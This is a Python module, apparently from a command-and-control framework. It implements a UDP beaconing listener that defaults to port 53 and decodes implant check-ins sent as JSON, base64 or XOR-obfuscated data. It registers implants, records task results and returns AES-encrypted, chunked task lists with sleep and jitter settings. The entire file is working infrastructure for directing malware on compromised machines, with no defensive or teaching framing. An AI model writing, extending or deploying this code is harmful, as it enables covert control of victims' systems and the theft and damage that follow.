"""
UDP Listener — UDP beaconing
"""

import asyncio
import socket
import logging
import time
import json
import base64
from typing import Optional, Dict, Any

from core.server import manager, crypto, C2Profile


class UDPListener:
    """UDP listener for beaconing"""
    
    def __init__(
        self,
        name: str,
        host: str = "0.0.0.0",
        port: int = 53,
        profile: Optional[C2Profile] = None,
        max_packet_size: int = 512
    ):
        self.name = name
        self.host = host
        self.port = port
        self.profile = profile or C2Profile()
        self.max_packet_size = max_packet_size
        self.running = False
        self._sock: Optional[socket.socket] = None
        self._task: Optional[asyncio.Task] = None
        self._clients: Dict[str, float] = {}
    
    async def start(self):
        """Start UDP listener"""
        self.running = True
        
        # Create UDP socket
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind((self.host, self.port))
        self._sock.setblocking(False)
        
        logging.info(f"[+] UDP listener '{self.name}' on {self.host}:{self.port}")
        
        self._task = asyncio.create_task(self._handle_loop())
    
    async def _handle_loop(self):
        """Main UDP handling loop"""
        loop = asyncio.get_event_loop()
        
        while self.running and self._sock:
            try:
                data, addr = await loop.sock_recvfrom(self._sock, self.max_packet_size)
                asyncio.create_task(self._handle_packet(data, addr))
            except BlockingIOError:
                await asyncio.sleep(0.01)
            except Exception as e:
                logging.error(f"UDP error: {e}")
                await asyncio.sleep(0.1)
    
    async def _handle_packet(self, data: bytes, addr: tuple):
        """Handle UDP packet"""
        try:
            # Try to decode as JSON
            decoded = data.decode()
            try:
                packet = json.loads(decoded)
            except json.JSONDecodeError:
                # Try base64 then JSON
                try:
                    decoded = base64.b64decode(data).decode()
                    packet = json.loads(decoded)
                except:
                    # Try XOR
                    try:
                        xored = bytes([b ^ 0xAA for b in data])
                        decoded = xored.decode()
                        packet = json.loads(decoded)
                    except:
                        logging.warning(f"Invalid UDP packet from {addr}")
                        return
            
            implant_id = packet.get("id")
            if not implant_id:
                return
            
            # Update last seen
            manager.update_last_seen(implant_id)
            
            # Check for registration
            if "register" in packet:
                manager.register(packet["register"])
                self._send_response(addr, {"status": "ok"})
                return
            
            # Check for task result
            if "task_id" in packet and "result" in packet:
                manager.complete_task(packet["task_id"], packet["result"])
            
            # Get pending tasks
            tasks = manager.get_pending_tasks(implant_id)
            implant = manager.get(implant_id)
            
            if implant:
                response = {
                    "tasks": tasks,
                    "sleep": implant["sleep"],
                    "jitter": implant["jitter"],
                    "timestamp": int(time.time())
                }
                self._send_response(addr, response)
                
        except Exception as e:
            logging.error(f"UDP packet error: {e}")
    
    def _send_response(self, addr: tuple, data: dict):
        """Send UDP response"""
        try:
            json_data = json.dumps(data).encode()
            # Encrypt
            encrypted = crypto.encrypt_aes(json_data)
            # Base64 encode for transport
            encoded = base64.b64encode(encrypted)
            
            if len(encoded) > self.max_packet_size:
                # Split into chunks
                chunks = [encoded[i:i+self.max_packet_size-100] for i in range(0, len(encoded), self.max_packet_size-100)]
                for i, chunk in enumerate(chunks):
                    chunk_data = json.dumps({
                        "chunk": i,
                        "total": len(chunks),
                        "data": chunk.decode()
                    }).encode()
                    self._sock.sendto(chunk_data, addr)
            else:
                self._sock.sendto(encoded, addr)
                
        except Exception as e:
            logging.error(f"UDP send error: {e}")
    
    async def stop(self):
        """Stop UDP listener"""
        self.running = False
        if self._task:
            self._task.cancel()
            try:
                await self._task
            except asyncio.CancelledError:
                pass
        if self._sock:
            self._sock.close()
        logging.info(f"[-] UDP listener '{self.name}' stopped")
    
    def is_running(self) -> bool:
        return self.running
    
    def get_info(self) -> Dict[str, Any]:
        return {
            "name": self.name,
            "protocol": "udp",
            "host": self.host,
            "port": self.port,
            "running": self.running
        }
